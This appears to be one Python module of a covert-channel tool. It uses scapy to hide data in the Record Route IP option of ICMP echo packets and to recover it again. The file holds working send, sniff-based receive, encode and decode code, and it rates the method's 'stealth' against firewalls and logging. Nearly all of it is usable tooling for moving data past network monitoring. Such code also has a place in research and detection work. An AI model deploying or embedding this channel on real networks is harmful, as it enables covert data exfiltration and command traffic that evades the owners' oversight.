"""
ICMP IP Options Encoding Mode - Covert Channel

Encodes data in IP header options field.
Uses rarely-used IP options to embed covert information.

Stealth: ⭐⭐ (IP options are uncommon and may be filtered/logged)
Capacity: ~4-8 bytes per packet (depends on options used)
"""

import logging
from typing import List, Optional
from scapy.all import IP, ICMP, Raw, IPOption

logger = logging.getLogger(__name__)


class IPOptionsEncoding:
    """
    IP Options encoding mode.
    
    Encodes data into IP header options field.
    Uses IP options to carry covert data while maintaining valid packet structure.
    
    IP options encoding provides lower stealth because:
    1. IP options are rarely used in modern networks
    2. Many firewalls strip or log packets with IP options
    3. Can trigger security alerts
    4. Limited space (max 40 bytes of options)
    
    However, it offers:
    - Higher capacity per packet (4-8 bytes)
    - No modification to ICMP payload
    - Can use multiple option types
    
    Encoding scheme:
    - Use IP options like Record Route, Timestamp, etc.
    - Encode data in option data fields
    - Support multiple options per packet
    """
    
    def __init__(self, bytes_per_packet: int = 4):
        """
        Initialize IP Options encoding mode.
        
        Args:
            bytes_per_packet: Number of bytes to encode per packet (1-8)
        """
        self.bytes_per_packet = min(max(bytes_per_packet, 1), 8)
        logger.debug(f"IPOptionsEncoding initialized with {self.bytes_per_packet} bytes/packet")
    
    def encode(self, data: bytes, target: str, identifier: int = 0x1337) -> List[IP]:
        """
        Encode data into ICMP packets with IP options.
        
        Args:
            data: Data to encode
            target: Target IP address
            identifier: ICMP identifier (default: 0x1337)
            
        Returns:
            List of ICMP packets with IP options containing encoded data
        """
        packets = []
        chunks = self._fragment_data(data)
        
        for seq, chunk in enumerate(chunks):
            # Create base ICMP packet
            icmp_pkt = ICMP(type=8, code=0, id=identifier, seq=seq)
            
            # Add small payload for realism
            payload = bytes([seq & 0xFF] * 8)
            icmp_pkt = icmp_pkt / Raw(load=payload)
            
            # Create IP packet with options containing data
            # Use Record Route option (type 7) to carry data
            # Format: [type][length][pointer][route_data...]
            option_data = self._create_option_data(chunk)
            
            ip_pkt = IP(dst=target, options=option_data) / icmp_pkt
            
            packets.append(ip_pkt)
            logger.debug(f"Packet {seq}: encoded {len(chunk)} bytes in IP options")
        
        logger.info(f"Encoded {len(data)} bytes into {len(packets)} packets with IP options")
        return packets
    
    def decode(self, packets: List[IP]) -> bytes:
        """
        Decode data from IP options in packets.
        
        Args:
            packets: List of IP packets
            
        Returns:
            Decoded data
        """
        data_chunks = []
        
        # Sort packets by ICMP sequence number if available
        sorted_packets = sorted(
            packets,
            key=lambda p: p[ICMP].seq if p.haslayer(ICMP) and hasattr(p[ICMP], 'seq') and p[ICMP].seq is not None else 0
        )
        
        for packet in sorted_packets:
            if not packet.haslayer(IP):
                continue
            
            # Extract data from IP options
            chunk = self._extract_option_data(packet)
            if chunk:
                data_chunks.append(chunk)
                
                seq = packet[ICMP].seq if packet.haslayer(ICMP) and hasattr(packet[ICMP], 'seq') else 0
                logger.debug(f"Decoded seq {seq}: {len(chunk)} bytes from IP options")
        
        # Combine chunks
        data = b''.join(data_chunks)
        logger.info(f"Decoded {len(data)} bytes from {len(packets)} packets")
        return data
    
    def _fragment_data(self, data: bytes) -> List[bytes]:
        """
        Fragment data into chunks based on bytes per packet.
        
        Args:
            data: Data to fragment
            
        Returns:
            List of data chunks
        """
        chunks = []
        for i in range(0, len(data), self.bytes_per_packet):
            chunk = data[i:i + self.bytes_per_packet]
            chunks.append(chunk)
        
        return chunks
    
    def _create_option_data(self, data: bytes) -> List:
        """
        Create IP options containing encoded data.
        
        Uses Record Route option (type 7) to carry arbitrary data.
        Option format: [type][length][pointer][data...]
        
        Record Route requires 4-byte aligned data (IP addresses).
        
        Args:
            data: Data to encode in option
            
        Returns:
            List of IPOption objects
        """
        # Record Route option: type=7
        # We'll abuse this option to carry our data
        # Format: type(1) + length(1) + pointer(1) + data
        
        # Pad data to ensure it fits Record Route constraints
        # Record Route expects 4-byte aligned data (IP addresses)
        # Minimum data size: 4 bytes
        min_size = max(self.bytes_per_packet, 4)
        
        # Align to 4-byte boundary
        aligned_size = ((len(data) + 3) // 4) * 4
        aligned_size = max(aligned_size, min_size)
        
        padded_data = data + b'\x00' * (aligned_size - len(data))
        
        # Create option as raw bytes
        # Type 7 (Record Route), length includes type+length+pointer+data
        option_length = 3 + len(padded_data)
        option_bytes = bytes([7, option_length, 4]) + padded_data
        
        # Return as IPOption
        return [IPOption(option_bytes)]
    
    def _extract_option_data(self, packet: IP) -> bytes:
        """
        Extract data from IP options.
        
        Args:
            packet: IP packet with options
            
        Returns:
            Extracted data bytes
        """
        if not hasattr(packet, 'options') or not packet.options:
            return b''
        
        # Extract data from options
        for option in packet.options:
            # Convert option to bytes
            try:
                option_bytes = bytes(option)
            except:
                continue
            
            # Check if it's type 7 (Record Route) - our covert channel
            if len(option_bytes) < 3:
                continue
            
            option_type = option_bytes[0]
            if option_type == 7:
                # Extract data (skip type, length, pointer - first 3 bytes)
                data = option_bytes[3:]
                # Remove padding
                data = data.rstrip(b'\x00')
                return data
        
        return b''
    
    def get_capacity(self) -> float:
        """
        Get bytes per packet capacity.
        
        Returns:
            Number of bytes per packet (1-8)
        """
        return float(self.bytes_per_packet)
    
    def get_stealth_rating(self) -> int:
        """
        Get stealth rating (1-5 stars).
        
        Returns:
            Stealth rating (2/5) - IP options are uncommon and often filtered
        """
        return 2
    
    def send(self, data: bytes, target: str, **kwargs) -> bool:
        """
        Send data using IP Options encoding mode.
        
        Args:
            data: Data to send
            target: Target IP address
            **kwargs: Additional options
            
        Returns:
            True if successful, False otherwise
        """
        try:
            from scapy.all import send
            
            identifier = kwargs.get('identifier', 0x1337)
            packets = self.encode(data, target, identifier)
            
            # Send packets
            for packet in packets:
                send(packet, verbose=False)
            
            logger.info(f"Sent {len(data)} bytes via IP Options mode to {target}")
            return True
            
        except Exception as e:
            logger.error(f"Failed to send via IP Options mode: {e}")
            return False
    
    def receive(self, timeout: int = 30, **kwargs) -> Optional[bytes]:
        """
        Receive data using IP Options encoding mode.
        
        Args:
            timeout: Receive timeout in seconds
            **kwargs: Additional options
            
        Returns:
            Received data, or None if timeout/error
        """
        try:
            from scapy.all import sniff
            
            # Sniff for ICMP packets
            packets = sniff(
                filter="icmp[icmptype] == 8",
                timeout=timeout,
                count=kwargs.get('count', 0)
            )
            
            if not packets:
                logger.warning("No ICMP packets received")
                return None
            
            data = self.decode(packets)
            logger.info(f"Received {len(data)} bytes via IP Options mode")
            return data
            
        except Exception as e:
            logger.error(f"Failed to receive via IP Options mode: {e}")
            return None
